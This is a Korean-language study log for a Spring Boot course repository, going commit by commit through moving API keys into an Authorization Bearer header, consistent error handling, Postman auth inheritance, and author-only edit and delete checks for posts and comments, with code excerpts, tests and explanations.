> **남은 문제 (23강)**: 인증정보가 **쿼리스트링**(URL)에 있습니다. URL 은 서버 접근 로그·브라우저 기록·프록시 로그에 그대로 남습니다.

**확인**: Postman CLI — requests 5 · assertions 6 · failed 0

## 016 · Authorization: Bearer 헤더

> 변경분: [`015...016`](https://github.com/zoek1211/auth/compare/015...016) · 강의 23~24강

apiKey 를 **쿼리스트링**에서 **HTTP 헤더 `Authorization`** 로 옮깁니다.

```http
POST /api/v1/posts
Content-Type: application/json
Authorization: Bearer c3819370-c0ec-4381-ab85-23a71670cb82

{ "title": "제목", "content": "내용" }
```

| 상황 | HTTP | resultCode | msg |
|---|---|---|---|
| 성공 | 201 | `201-1` | `{id}번 글이 작성되었습니다.` |
| 형식 오류 (30~50자 아님) | 400 | `400-1` | `authorization-Size-size must be between 30 and 50` |
| 존재하지 않는 apiKey | 401 | `401-1` | `존재하지 않는 apiKey 입니다.` |
| 헤더 누락 | 400 | — | 스프링 기본 오류 JSON (RsData 아님) → **25강에서 처리** |
| 쿼리스트링 `?apiKey=` (15강 방식) | 400 | — | 무시됨 → 헤더 누락과 같음 |

**HTTP 헤더는 일종의 해시맵입니다** (23강)
- 키-값 쌍. 키(헤더 이름)는 **대소문자를 구분하지 않습니다** (`authorization` = `Authorization`).
- 인증(`Authorization`, `Cookie`), 콘텐츠(`Content-Type`), 캐시(`Cache-Control`) 등 요청의 **부가 정보**를 담습니다.
- **Bearer** = "소지자". 이 토큰을 **가진 사람이 누구든** 그 권한을 쓸 수 있다는 뜻입니다. (현금처럼)

**바꾼 점**
- [`ApiV1PostController.write`](https://github.com/zoek1211/auth/blob/016/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java) — `@RequestHeader("Authorization") String authorization` → `"Bearer "` 제거 후 조회
- [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/016/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)
  - 모든 작성 요청: `.param("apiKey", ...)` → `.header("Authorization", "Bearer " + ...)`
  - 헤더 누락 → 400 + `MissingRequestHeaderException` (현재 동작 고정)
  - 형식 오류 메시지 `authorization-Size-...`, 쿼리스트링 apiKey 는 더 이상 인증 안 됨
  - (강의에 없음) `"Bearer "` 없이 apiKey 만 보내도 통과 — `replace` 방식의 한계를 테스트로 고정
- [`ApiV1MemberControllerTest`](https://github.com/zoek1211/auth/blob/016/src/test/java/com/back/domain/member/member/controller/ApiV1MemberControllerTest.java) — 가입 → 로그인 → 글 작성 흐름도 헤더로
- [`postman/auth.postman_collection.json`](https://github.com/zoek1211/auth/blob/016/postman/auth.postman_collection.json) (24강)
  - `글/작성`: **Authorization 탭 → Bearer Token → `{{apiKey}}`** (Headers 탭에 직접 쓰지 않음)
  - `작성 - 쿼리스트링 apiKey (더 이상 안 됨)` 요청 추가 (400 확인)

**핵심 코드**

```java
// ApiV1PostController.write (016)
public RsData<PostDto> write(
        @RequestBody @Valid PostWriteReqBody reqBody,
        // 헤더 이름 지정. required 기본값 true → 없으면 MissingRequestHeaderException (25강에서 처리)
        // "Bearer " 7자 + UUID 36자 = 43자 → @Size(30~50) 범위 안
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    // "Bearer <apiKey>" → "<apiKey>"
    String apiKey = authorization.replace("Bearer ", "");

    // 여기부터는 15강과 같다: apiKey 의 주인 = 요청자
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
    // ...
}
```

```java
// 테스트: 헤더로 보낸다
mvc.perform(post("/api/v1/posts")
        .header("Authorization", "Bearer " + apiKeyOf("user1"))
        ...)

// 헤더 누락: 어떤 예외로 끝났는지까지 확인한다
.andExpect(status().isBadRequest())
.andExpect(result -> assertThat(result.getResolvedException())
        .isInstanceOf(MissingRequestHeaderException.class));
```

**Postman (24강)** — `Headers` 탭에 `Authorization` 을 직접 쓰지 말고, **`Authorization` 탭 → Type: Bearer Token → Token: `{{apiKey}}`**.
Postman 이 `Authorization: Bearer <값>` 헤더를 알아서 만들어 줍니다. (Headers 탭의 숨겨진 자동 헤더에서 확인 가능)

**실행 확인 — curl**

![curl: 로그인 → Bearer 헤더로 글 작성 201, 형식 오류 400-1, 헤더 누락 400(스프링 기본 오류)](docs/images/curl-bearer.png)

**실행 확인 — Postman CLI** (로그인 → apiKey 자동 저장 → Bearer 로 글 작성 → 쿼리스트링은 400)

![Postman CLI 컬렉션 실행: Bearer 토큰으로 글 작성](docs/images/postman-cli-run-bearer.png)

**코드 읽기**
- **왜 헤더인가?** URL(쿼리스트링 포함)은 서버 접근 로그·브라우저 기록·프록시 로그에 그대로 남습니다.
  `Authorization` 헤더는 보통 기록되지 않고, 인증정보를 담는 **표준 위치**라 클라이언트 도구들도 이를 전제로 합니다.
- **암호화는 아니다**: 헤더로 옮겨도 **HTTPS 가 아니면** 네트워크에서 그대로 보입니다. 헤더는 "기록에 덜 남는 위치"일 뿐입니다.
- **`@Size` 범위가 그대로인 이유**: 검증 대상이 apiKey(36자)에서 `"Bearer " + apiKey`(43자)로 바뀌었지만 30~50 안에 들어갑니다.
  메시지의 필드 이름은 **파라미터 이름**을 따라 `apiKey-...` → `authorization-...` 으로 바뀝니다.
- **헤더 누락이 RsData 가 아닌 이유**: `@RequestHeader` 누락은 컨트롤러에 들어오기 **전에** `MissingRequestHeaderException` 이 나고,
  `GlobalExceptionHandler` 에 처리기가 없어 스프링 기본 오류 응답(dev 에서는 스택트레이스까지!)이 나갑니다.
- **`replace("Bearer ", "")` 의 한계**: 접두어가 없어도, 중간에 있어도 그냥 지웁니다. `"Bearer "` 없이 키만 보내도 통과합니다(t15).
  엄격하게 하려면 `startsWith("Bearer ")` 를 확인하고 아니면 401 을 주면 됩니다. 강의 계약을 따르기 위해 지금은 그대로 둡니다.

> **남은 문제 (25강)**: 헤더 누락 응답이 다른 오류들과 양식이 다릅니다 (RsData 아님, 스택트레이스 노출).

**확인**
- `./gradlew test` — 34개 통과
- 실제 서버 + curl, Postman CLI (requests 6 · assertions 7 · failed 0)

## 017 · 정리: V2 강의 코드와 다른 점

> 변경분: [`016...017`](https://github.com/zoek1211/auth/compare/016...017)

강사 저장소 [`023`](https://github.com/jhs512/p-14181-2/tree/023) 과 이 저장소 [`016`](https://github.com/zoek1211/auth/tree/016) 을 주석을 빼고 비교했습니다.
**운영 코드(회원 컨트롤러·DTO·서비스, 글 작성)는 같습니다.** URL, 헤더 처리, resultCode, msg, DTO 필드 모두 일치합니다.

| 구분 | 강사 코드 (`023`) | 이 저장소 (`016`) |
|---|---|---|
| 커밋 단위 | `018`, `018-2`, `019`, `020`, `020-2`, `023` (테스트 커밋 / 구현 커밋 분리) | 의미 단위 5개 (`012`~`016`), 각 커밋에 테스트 포함 |
| Swagger | 회원 API 에 `@Operation` 없음 | `@Operation(summary = "회원가입" / "로그인")` 추가 |
| 회원 테스트 | 가입 성공, 로그인 성공 | + 중복 가입 409(회원 수 불변), 검증 실패 400, 로그인 401-1/401-2(data 없음), 응답에 username/password/apiKey 미노출, **가입 → 로그인 → 글 작성** 전체 흐름 |
| 서비스 테스트 | 없음 | `MemberServiceTest.t7` — 컨트롤러 없이 서비스 직접 호출해도 409-1 (규칙이 서비스에 있음을 고정) |
| 글 작성 테스트 | 성공 케이스에 헤더 추가 | + 헤더 누락 400(`MissingRequestHeaderException`), 형식 오류 `authorization-Size-...`, 쿼리스트링 apiKey 거부, `Bearer ` 없이도 통과(한계 고정) |
| Postman | 강의 화면에서 GUI 로 설정 | [`postman/auth.postman_collection.json`](postman/auth.postman_collection.json) 커밋, Postman CLI 로 실행 검증 |
| 주석 | 거의 없음 | 강의 번호와 이유를 담은 공부용 주석 |

**계획 체크**: [`tasks/plan-v2.md`](tasks/plan-v2.md) 모두 완료 (push 는 요청 시)

**범위 밖 (후속 강의)**: 헤더 누락 `MissingRequestHeaderException` RsData 처리(25강), 인증 로직 공통화(Rq 등),
댓글 작성 인증, 수정·삭제 인가, 비밀번호 암호화, 쿠키·JWT·Spring Security

## 019 · 헤더 누락도 RsData 로 (MissingRequestHeaderException)

> 변경분: [`018...019`](https://github.com/zoek1211/auth/compare/018...019) · 강의 25강

016 의 남은 문제: `Authorization` 헤더가 **아예 없으면** 스프링 기본 오류 JSON 이 나간다(RsData 아님, dev 에서는 스택트레이스까지).
`GlobalExceptionHandler` 에 처리기를 추가해 다른 검증 실패와 같은 `400-1` 로 맞춥니다.

| 상황 | 016 | 019 |
|---|---|---|
| 헤더 없음 | 400 · 스프링 기본 오류 | 400 · `400-1` · `Authorization-NotBlank-Required request header ...` |
| 헤더 형식 오류 | 400 · `400-1` · `authorization-Size-...` | (그대로) |

**바꾼 점**
- [`GlobalExceptionHandler`](https://github.com/zoek1211/auth/blob/019/src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java) — `@ExceptionHandler(MissingRequestHeaderException.class)` 추가
- [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/019/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java) — t11(헤더 없음), t14(쿼리스트링 apiKey) 의 기대값을 RsData `400-1` 로 수정

**핵심 코드**

```java
// GlobalExceptionHandler (019)
// 헤더가 "아예 없으면" @NotBlank 검증까지 가지도 못한다.
// 스프링이 파라미터 값을 만드는 단계(컨트롤러 호출 전)에서 이 예외를 던지기 때문.
@ExceptionHandler(MissingRequestHeaderException.class)
public ResponseEntity<RsData<Void>> handle(MissingRequestHeaderException ex) {
    return new ResponseEntity<>(
            new RsData<>(
                    "400-1",
                    "%s-%s-%s".formatted(
                            ex.getHeaderName(),     // "Authorization"
                            "NotBlank",             // 없다 = 비어 있다 → 다른 400-1 과 같은 모양
                            ex.getLocalizedMessage()
                    )
            ),
            BAD_REQUEST
    );
}
```

```java
// 테스트: 이제 RsData 로 온다
.andExpect(status().isBadRequest())
.andExpect(jsonPath("$.resultCode").value("400-1"))
.andExpect(jsonPath("$.msg").value(Matchers.startsWith("Authorization-NotBlank-")));
```

**실행 확인 — curl**

![curl: Authorization 헤더 없이 글 작성 → RsData 400-1](docs/images/curl-missing-header.png)

**코드 읽기**
- **헤더 "형식 오류"와 "누락"은 다른 단계에서 터진다**
  - 있는데 짧다 → 값은 만들어졌고 `@Validated` AOP 가 검증 → `ConstraintViolationException`
  - 아예 없다 → 값을 만들 수 없어서 **검증 전에** `MissingRequestHeaderException`
- **왜 `ResponseEntity` 로 반환하나?** 예외 처리기는 컨트롤러가 아니라서 `ResponseAspect`(RsData → 상태코드)가 동작하지 않습니다.
  상태코드를 직접 정해야 하므로 다른 400 처리기들처럼 `ResponseEntity` 로 감쌉니다.
- 메시지의 헤더 이름이 `Authorization`(대문자)인 이유: 016 의 형식 오류 메시지는 **파라미터 이름**(`authorization`)을,
  이번 처리기는 **`@RequestHeader` 에 적은 헤더 이름**을 쓰기 때문입니다.

**확인**
- `./gradlew test` — 34개 통과
- 실제 서버 + curl

## 020 · Postman: 인증정보 상속 (콜렉션 → 폴더 → 요청)

> 변경분: [`019...020`](https://github.com/zoek1211/auth/compare/019...020) · 강의 26강 (Postman 설정 강의, 서버 코드 변경 없음)

24강까지는 인증이 필요한 요청마다 Authorization 탭에서 Bearer 토큰을 설정했습니다.
앞으로 수정·삭제·댓글까지 인증이 붙으면 매번 반복해야 하므로, **콜렉션 수준에 한 번만** 설정하고 나머지는 상속받게 합니다.

| 수준 | 설정 | 이유 |
|---|---|---|
| 콜렉션 `auth` | **Bearer Token `{{apiKey}}`** | 기본값: 모든 요청에 적용 |
| 폴더 `회원` | No Auth | 가입·로그인은 apiKey 가 **없을 때** 하는 요청 |
| 폴더 `글` | (Inherit) | 콜렉션 설정 그대로 |
| 요청 `글/작성` | (Inherit auth from parent) | 24강에서 직접 넣었던 Bearer 설정 제거 |
| 요청 `작성 - 없는 apiKey` | Bearer `0000…` | 요청 수준에서 덮어쓰기 |
| 요청 `작성 - 쿼리스트링 apiKey` | No Auth | 상속을 끊지 않으면 콜렉션 Bearer 헤더가 붙어서 **성공해 버린다** |

**상속 우선순위**: 요청 > 폴더 > 콜렉션 — 가장 가까운 설정이 이깁니다.

**바꾼 점**
- [`postman/auth.postman_collection.json`](https://github.com/zoek1211/auth/blob/020/postman/auth.postman_collection.json)
  - 최상위 `"auth"`(콜렉션 수준) 추가, `회원` 폴더 `noauth`, `글/작성` 의 요청 수준 `auth` 제거
  - 쿼리스트링 요청 테스트: 400 + `resultCode` `400-1` (019 부터 RsData)

**핵심 코드** (컬렉션 JSON)

```jsonc
{
  "info": { "name": "auth", ... },
  // 26강: 콜렉션 수준 인증 — 하위 폴더·요청의 기본값
  "auth": { "type": "bearer", "bearer": [{ "key": "token", "value": "{{apiKey}}" }] },
  "item": [
    { "name": "회원", "auth": { "type": "noauth" }, "item": [ /* 회원가입, 로그인 */ ] },
    { "name": "글", "item": [
        { "name": "작성", "request": { /* auth 없음 → 상속 */ } },
        { "name": "작성 - 없는 apiKey", "request": { "auth": { "type": "bearer", ... "0000..." } } }
    ] }
  ]
}
```

**실행 확인** — 컬렉션 JSON 의 인증 설정을 트리로 요약한 것 + Postman CLI 실행 (실패 0)

![Postman 인증 상속 구조와 CLI 실행 결과](docs/images/postman-auth-inherit.png)

**코드 읽기**
- JSON 에서 **`auth` 키가 없으면 = Inherit** 입니다. Postman GUI 의 "Inherit auth from parent" 가 이것입니다.
- **No Auth 와 Inherit 은 다릅니다.** No Auth 는 "인증 없음"을 명시해 상속을 **끊고**, Inherit 은 부모를 따릅니다.
- 로그인 요청의 Post-response 스크립트가 `apiKey` 콜렉션 변수를 바꾸면(22강), 상속받는 모든 요청의 토큰이 같이 바뀝니다.

**확인**
- `./gradlew test` — 34개 통과 (서버 코드 변경 없음)
- 실제 서버 + Postman CLI (requests 6 · assertions 7 · failed 0)

## 021 · 글 수정: 인증 + 인가(작성자 본인만)

> 변경분: [`020...021`](https://github.com/zoek1211/auth/compare/020...021) · 강의 27강

지금까지 글 수정은 **누구나**(헤더 없이도) 할 수 있었습니다. 두 단계를 붙입니다.

| 단계 | 질문 | 실패 시 | 이 저장소 |
|---|---|---|---|
| **인증** (Authentication) | 너 **누구**야? | 401 Unauthorized | 헤더 apiKey → 회원 (작성과 같은 코드) |
| **인가** (Authorization) | 너 이거 **해도 돼**? | 403 Forbidden | 요청자 id == 글 작성자 id ? |

> 헷갈리는 이름: HTTP 헤더 이름은 `Authorization`(인가)인데 실제로 담는 건 **인증** 정보입니다. 역사적인 이름일 뿐이에요.

**바꾼 점**
- [`ApiV1PostController.modify`](https://github.com/zoek1211/auth/blob/021/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java) — `@RequestHeader("Authorization")` + 작성자 체크
- [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/021/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)
  - t2 글 수정: 글 작성자의 apiKey 로 요청
  - (강의에 없음) t16 남의 글 수정 → 403-1 + 제목 그대로, t17 헤더 없음 → 400-1
- Postman: `글/수정`(1번 글, 원래 값으로 수정 → 여러 번 실행해도 같음), `수정 - 남의 글 (403)`(3번 글)

**핵심 코드**

```java
// ApiV1PostController.modify (021)
public RsData<Void> modify(
        @PathVariable int id,
        @RequestBody @Valid PostModifyReqBody reqBody,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    // ① 인증: 너 누구야? → 401  (작성 메서드와 똑같은 두 줄 — 33강에서 Rq 로 모은다)
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));

    Post post = postService.findById(id).get();

    // ② 인가: 너 이거 해도 돼? → 403
    // 객체(==)가 아니라 id 로 비교: post.getAuthor() 는 LAZY 프록시일 수 있다.
    if (actor.getId() != post.getAuthor().getId())
        throw new ServiceException("403-1", "글 수정 권한이 없습니다.");

    postService.modify(post, reqBody.title, reqBody.content);
    // ...
}
```

```java
// 테스트: user2 가 user1 의 1번 글을 고치려 한다
.header("Authorization", "Bearer " + apiKeyOf("user2"))
...
.andExpect(status().isForbidden())
.andExpect(jsonPath("$.resultCode").value("403-1"));
assertThat(postService.findById(id).get().getTitle()).isEqualTo("제목 1"); // 안 바뀜
```

**실행 확인 — curl** (user1 로 로그인 → 본인 글 200, 남의 글 403)

![curl: 본인 글 수정 200, 남의 글 수정 403-1](docs/images/curl-post-modify-403.png)

**코드 읽기**
- **왜 id 비교인가?** `Post.author` 는 `@ManyToOne(fetch = LAZY)` 라서 `post.getAuthor()` 가 진짜 `Member` 가 아니라
  **Hibernate 프록시**(Member 를 상속한 가짜 객체)일 수 있습니다. 같은 회원이어도 `==` 가 false 가 될 수 있죠.
  프록시도 `getId()` 는 DB 조회 없이 알고 있으므로 id 비교가 안전하고 쌉니다. (`int` 라서 `!=`, `Integer` 였다면 `equals`)
- **순서**: 인증 → 조회 → 인가 → 수정. 인가가 실패하면 예외로 끝나므로 `modify` 는 호출되지 않습니다.
- **401 과 403 의 차이**: 401 = "누군지 모르겠다(다시 로그인)", 403 = "누군지는 아는데 안 된다(로그인해도 소용없음)".

> **남은 문제**: 작성 메서드의 인증 두 줄이 수정에 그대로 복붙됐습니다. 삭제·댓글까지 붙으면 6번 반복됩니다 → 33강

**확인**
- `./gradlew test` — 36개 통과
- 실제 서버 + curl, Postman CLI (requests 8 · assertions 9 · failed 0)

## 022 · 글 삭제: 인증 + 인가

> 변경분: [`021...022`](https://github.com/zoek1211/auth/compare/021...022) · 강의 28강

수정(021)과 같은 패턴을 삭제에도 붙입니다. 인증 → 조회 → 인가 → 삭제.

| 상황 | HTTP | resultCode | msg |
|---|---|---|---|
| 본인 글 | 200 | `200-1` | `{id}번 글이 삭제되었습니다.` |
| 남의 글 | 403 | `403-1` | `글 삭제 권한이 없습니다.` |
| 헤더 없음 | 400 | `400-1` | `Authorization-NotBlank-...` |

**바꾼 점**
- [`ApiV1PostController.delete`](https://github.com/zoek1211/auth/blob/022/src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java) — 헤더 파라미터 + 인증 + 작성자 체크
- [`ApiV1PostControllerTest`](https://github.com/zoek1211/auth/blob/022/src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java)
  - t3 글 삭제: 작성자의 apiKey 로 + 실제로 지워졌는지 확인
  - (강의에 없음) t18 남의 글 삭제 → 403-1 + 글이 남아 있음
- Postman
  - `글/작성` 테스트가 만든 글 번호를 콜렉션 변수 `lastPostId` 에 저장
  - `삭제 - 본인 글`(`{{lastPostId}}`) · `삭제 - 남의 글 (403)` 추가 → 샘플 글(1~3번)은 지우지 않아서 **몇 번을 실행해도 결과가 같다**

**핵심 코드**

```java
// ApiV1PostController.delete (022)
public RsData<Void> delete(
        @PathVariable int id,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    // ① 인증 → 401 (세 번째 복붙)
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));

    Post post = postService.findById(id).get();

    // ② 인가 → 403
    if (actor.getId() != post.getAuthor().getId())
        throw new ServiceException("403-1", "글 삭제 권한이 없습니다.");

    postService.delete(post);
    // ...
}
```

```javascript
// Postman 글/작성 Post-response: 방금 만든 글 번호 저장 → 다음 요청이 그 글만 지운다
pm.collectionVariables.set("lastPostId", pm.response.json().data.id);
```

**실행 확인 — curl** (방금 쓴 내 글 삭제 200, 남의 글 403 → 3번 글은 그대로)

![curl: 본인 글 삭제 200, 남의 글 삭제 403-1](docs/images/curl-post-delete-403.png)

**코드 읽기**
- **강사 코드와 메시지가 다릅니다.** 강사 `028` 은 삭제에도 `"글 수정 권한이 없습니다."` 가 복붙돼 있어요(강사도 36강에서 고침).
  resultCode(`403-1`)는 그대로 두고 메시지만 `삭제` 로 씁니다. → **복붙의 위험을 보여주는 예시**이기도 합니다.
- **테스트에서 "DB 가 그대로인지"까지 확인하는 이유**: 응답이 403 이어도 코드 순서가 잘못돼 삭제 **후에** 체크하면 이미 지워졌을 수 있습니다.
  (여기서는 같은 트랜잭션이라 롤백되겠지만, 그 보장에 기대지 않고 "체크가 먼저"라는 의도를 테스트로 고정합니다.)

**확인**
- `./gradlew test` — 37개 통과
- 실제 서버 + curl, Postman CLI 두 번 연속 실행 (requests 10 · assertions 11 · failed 0)

## 023 · 댓글 작성: 작성자 = 요청자

> 변경분: [`022...023`](https://github.com/zoek1211/auth/compare/022...023) · 강의 29강

5강부터 남아 있던 임시 코드 `memberService.findByUsername("user1")` — **누가 보내든 댓글 작성자는 user1** — 을 없앱니다.
글 작성과 같은 방식으로 헤더 apiKey 의 주인을 작성자로 합니다.

**바꾼 점**
- [`ApiV1PostCommentController`](https://github.com/zoek1211/auth/blob/023/src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java)
  - `write`: `@RequestHeader("Authorization")` + apiKey → 회원 (401-1)
  - 클래스에 `@Validated` 추가 (강사 코드에는 없음 — 아래 "코드 읽기")
- [`ApiV1PostCommentControllerTest`](https://github.com/zoek1211/auth/blob/023/src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java)
  - t5 댓글 작성: user1 의 apiKey 를 헤더로
  - (강의에 없음) t6 **user3** 으로 작성 → `authorName` = 유저3 (user1 고정이 아님을 확인), t7 없는 apiKey → 401-1 + 댓글 수 그대로, t8 형식 오류 → 400-1
- Postman: `댓글` 폴더 + `댓글/작성` (만든 댓글 번호를 `lastCommentId` 에 저장)

**핵심 코드**

```java
// ApiV1PostCommentController.write (023)
public RsData<PostCommentDto> write(
        @PathVariable int postId,
        @Valid @RequestBody PostCommentWriteReqBody reqBody,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    // Before (5강~): Member actor = memberService.findByUsername("user1").get();
    // After  (29강): 헤더 apiKey 의 주인이 작성자 (네 번째 복붙)
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));

    Post post = postService.findById(postId).get();
    PostComment postComment = postService.writeComment(actor, post, reqBody.content);
    // ...
}
```

**실행 확인 — curl** (user3 으로 로그인 → 작성자 유저3, 헤더 없으면 400-1)

![curl: user3 의 apiKey 로 댓글 작성 → authorName 유저3, 헤더 없이 → 400-1](docs/images/curl-comment-write.png)

**코드 읽기**
- **왜 `@Validated` 를 붙였나?** 파라미터에 직접 붙인 `@NotBlank @Size` 는 클래스에 `@Validated` 가 있어야 동작합니다(9강).
  강사 `029` 의 댓글 컨트롤러에는 없어서, `"Bearer short-key"` 를 보내면 검증 없이 DB 조회까지 가서 401-1 이 됩니다.
  여기서는 글 컨트롤러와 같게 400-1 이 나도록 붙였습니다 (t8 이 이 차이를 고정).
- **테스트를 user3 으로 하는 이유**: user1 로만 테스트하면 "user1 고정 코드"가 남아 있어도 통과합니다. 다른 회원으로 보내야 진짜로 바뀌었는지 알 수 있습니다.

**확인**
- `./gradlew test` — 40개 통과
- 실제 서버 + curl, Postman CLI (requests 11 · assertions 12 · failed 0)

## 024 · 댓글 수정·삭제: 인증 + 인가

> 변경분: [`023...024`](https://github.com/zoek1211/auth/compare/023...024) · 강의 30강

글 수정·삭제(021·022)와 같은 패턴을 댓글에도 붙입니다. 이제 인증이 필요한 6개 요청이 모두 보호됩니다.

| 요청 | 인증(401) | 인가(403) |
|---|---|---|
| 글 작성 | 016 | - |
| 글 수정 · 삭제 | 021 · 022 | 글 작성자 본인 |
| 댓글 작성 | 023 | - |
| **댓글 수정 · 삭제** | **024** | **댓글** 작성자 본인 (`댓글 수정 권한이 없습니다.` / `댓글 삭제 권한이 없습니다.`) |

**바꾼 점**
- [`ApiV1PostCommentController`](https://github.com/zoek1211/auth/blob/024/src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java) — `modify`, `delete` 에 헤더 + 인증 + 댓글 작성자 체크
- [`ApiV1PostCommentControllerTest`](https://github.com/zoek1211/auth/blob/024/src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java)
  - t3 삭제 · t4 수정: 댓글 작성자의 apiKey 로
  - (강의에 없음) t9 남의 댓글 수정 → 403-1 + 내용 그대로, t10 **글 작성자(user1)가** 남의 댓글 삭제 → 403-1 + 댓글 그대로
- Postman `댓글` 폴더: 수정·삭제 - 본인 댓글(`{{lastCommentId}}`), 수정·삭제 - 남의 댓글 (403)

**핵심 코드**

```java
// ApiV1PostCommentController.delete (024) — modify 도 같은 모양
public RsData<Void> delete(
        @PathVariable int postId,
        @PathVariable int id,
        @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
) {
    // ① 인증 → 401 (다섯 번째 복붙)
    String apiKey = authorization.replace("Bearer ", "");
    Member actor = memberService.findByApiKey(apiKey)
            .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));

    Post post = postService.findById(postId).get();
    PostComment postComment = post.findCommentById(id).get();

    // ② 인가 → 403. 비교 대상은 "글" 작성자가 아니라 "댓글" 작성자
    if (actor.getId() != postComment.getAuthor().getId())
        throw new ServiceException("403-1", "댓글 삭제 권한이 없습니다.");

    postService.deleteComment(post, postComment);
    // ...
}
```

**실행 확인 — curl** (1번 글 작성자 user1 이 그 글에 달린 user2 의 댓글을 수정·삭제 → 둘 다 403, 댓글은 그대로)

![curl: 남의 댓글 수정 403-1, 삭제 403-1, 댓글 그대로](docs/images/curl-comment-403.png)

**코드 읽기**
- **"내 글에 달린 댓글은 내가 지울 수 있어야 하지 않나?"** — 서비스마다 정책이 다릅니다. 이 강의의 규칙은 "댓글 작성자 본인만".
  t10 이 "글 작성자도 안 된다"를 고정해서, 나중에 정책을 바꾸면 테스트가 알려줍니다.
- **복붙이 6곳이 됐습니다.** 글(작성·수정·삭제) + 댓글(작성·수정·삭제) 모두 아래 세 줄이 똑같습니다.
  ```java
  @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
  String apiKey = authorization.replace("Bearer ", "");
  Member actor = memberService.findByApiKey(apiKey).orElseThrow(...);
  ```
  인증 방식이 바뀌면(예: 쿠키, JWT) 6곳을 모두 고쳐야 합니다.

> **남은 문제**: 인증 코드 중복 6곳 → 31~33강에서 `Rq` 로 모은다

**확인**
- `./gradlew test` — 42개 통과
- 실제 서버 + curl, Postman CLI 두 번 연속 실행 (requests 15 · assertions 16 · failed 0)

## 025 · Rq: @RequestScope 빈과 프록시

> 변경분: [`024...025`](https://github.com/zoek1211/auth/compare/024...025) · 강의 31~32강

024 의 남은 문제(인증 코드 6곳 복붙)를 해결할 **그릇**을 먼저 만듭니다.
`Rq`(Request) = 컨트롤러들이 공통으로 쓰는 "현재 요청" 관련 기능을 모아둘 빈. 이 커밋에서는 빈과 스코프만 준비하고, 코드는 026 에서 옮깁니다.

**빈 스코프 비교** (31강)

| 스코프 | 인스턴스 | 수명 | 예 |
|---|---|---|---|
| Singleton (기본) | 앱 전체에 1개 | 앱 시작 ~ 종료 | 컨트롤러, 서비스, 리포지터리 |
| Application | ServletContext 당 1개 | 〃 | |
| Session | HTTP 세션마다 | 세션 동안 | |
| **Request** | **HTTP 요청마다** | **요청 시작 ~ 응답** | **`Rq`** |
| Prototype | 빈을 꺼낼 때마다 | 가장 짧음 | |

**바꾼 점**
- [`Rq`](https://github.com/zoek1211/auth/blob/025/src/main/java/com/back/global/rq/Rq.java) — `@Component @RequestScope` (아직 메서드 없음, Javadoc 에 스코프·프록시 설명)
- [`RqTest`](https://github.com/zoek1211/auth/blob/025/src/test/java/com/back/global/rq/RqTest.java) (신규, 강의는 println 으로 확인)
  - t1 주입된 `rq` 는 CGLIB **프록시** / t2 같은 요청 → 같은 실제 객체 / t3 다른 요청 → 다른 객체 / t4 요청 밖 → `ScopeNotActiveException`

**핵심 코드**

```java
// Rq (025)
@Component
@RequestScope   // = @Scope(value = "request", proxyMode = ScopedProxyMode.TARGET_CLASS)
public class Rq {
}
```

```java
// RqTest (025) — 프록시가 "지금 요청"의 실제 Rq 로 연결해 주는지 확인
@Autowired
private Rq rq;  // 싱글톤(테스트/컨트롤러)이 받는 건 프록시

private Object currentTarget() {
    return ((ScopedObject) rq).getTargetObject();   // 프록시 → 현재 요청의 실제 Rq
}

@Test
void t2() {   // 같은 요청 안에서는 같은 객체
    startRequest();
    assertThat(currentTarget()).isSameAs(currentTarget());
}

@Test
void t3() {   // 요청이 다르면 다른 객체
    startRequest(); Object inRequest1 = currentTarget();
    startRequest(); Object inRequest2 = currentTarget();
    assertThat(inRequest1).isNotSameAs(inRequest2);
}
```

**프록시가 실제 Rq 로 연결하는 흐름** (32강)

```mermaid
sequenceDiagram
    participant C as Client
    participant Ctl as ApiV1PostController (싱글톤)
    participant P as Rq 프록시 (주입된 것)
    participant R1 as Rq #1 (요청 1 전용)
    participant R2 as Rq #2 (요청 2 전용)
    C->>Ctl: 요청 1
    Ctl->>P: rq.getActor()
    P->>R1: 요청 1 의 Rq 가 없으니 생성 후 호출
    Ctl->>P: rq.xxx() (같은 요청에서 또)
    P->>R1: 이미 있는 Rq #1 호출 (새로 안 만듦)
    Ctl-->>C: 응답 1 → Rq #1 소멸
    C->>Ctl: 요청 2 (F5 다시 누름)
    Ctl->>P: rq.getActor()
    P->>R2: 요청 2 의 Rq 생성 후 호출
    Ctl-->>C: 응답 2 → Rq #2 소멸
```

**실행 확인**

![RqTest 4개 통과: 프록시, 같은 요청 같은 객체, 다른 요청 다른 객체, 요청 밖 예외](docs/images/rqtest.png)

